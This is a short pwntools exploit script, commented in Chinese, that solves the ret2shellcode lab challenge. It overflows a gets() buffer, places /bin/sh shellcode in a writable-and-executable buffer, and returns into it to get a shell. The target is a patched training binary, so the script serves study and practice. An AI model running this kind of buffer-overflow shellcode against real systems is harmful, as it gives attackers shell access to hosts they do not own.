#!/usr/bin/env python3
"""ret2shellcode：buf2 所在段 RWX，把 shellcode 写入 buf2 并返回过去执行。

环境说明：
    官方 ret2shellcode 依赖旧内核把数据段映射为 RWX。现代内核按 ELF
    程序头严格映射，官方二进制的数据段只有 RW，执行 buf2 会 SIGSEGV。
    bin/ret2shellcode_rwx 是用 LIEF 仅把数据 LOAD 段的权限恢复为 RWE
    后的版本（代码、地址、偏移全部不变），等价于题目预期的实验环境。

偏移推导：
    gets 的目标缓冲区位于 ebp-0x6c，返回地址位于 ebp+4，填充 112 字节。
布局：
    [shellcode][填充到 112 字节][p32(buf2)]
    strncpy(buf2, s, 100) 会把前 100 字节复制到 buf2。
"""
from pwn import args, asm, context, p32, shellcraft

from common import prove_shell, show, start, target

context.arch = "i386"
BIN_NAME = "ret2shellcode_rwx"
elf = target(BIN_NAME)

OFFSET = 0x6C + 4
BUF2 = 0x0804A080

shellcode = asm(shellcraft.sh())
payload = shellcode.ljust(OFFSET, b"\x90") + p32(BUF2)

sh = start(BIN_NAME)
sh.recvuntil(b"!!!")
sh.sendline(payload)

if args.INTERACTIVE:
    sh.interactive()
else:
    show(prove_shell(sh))
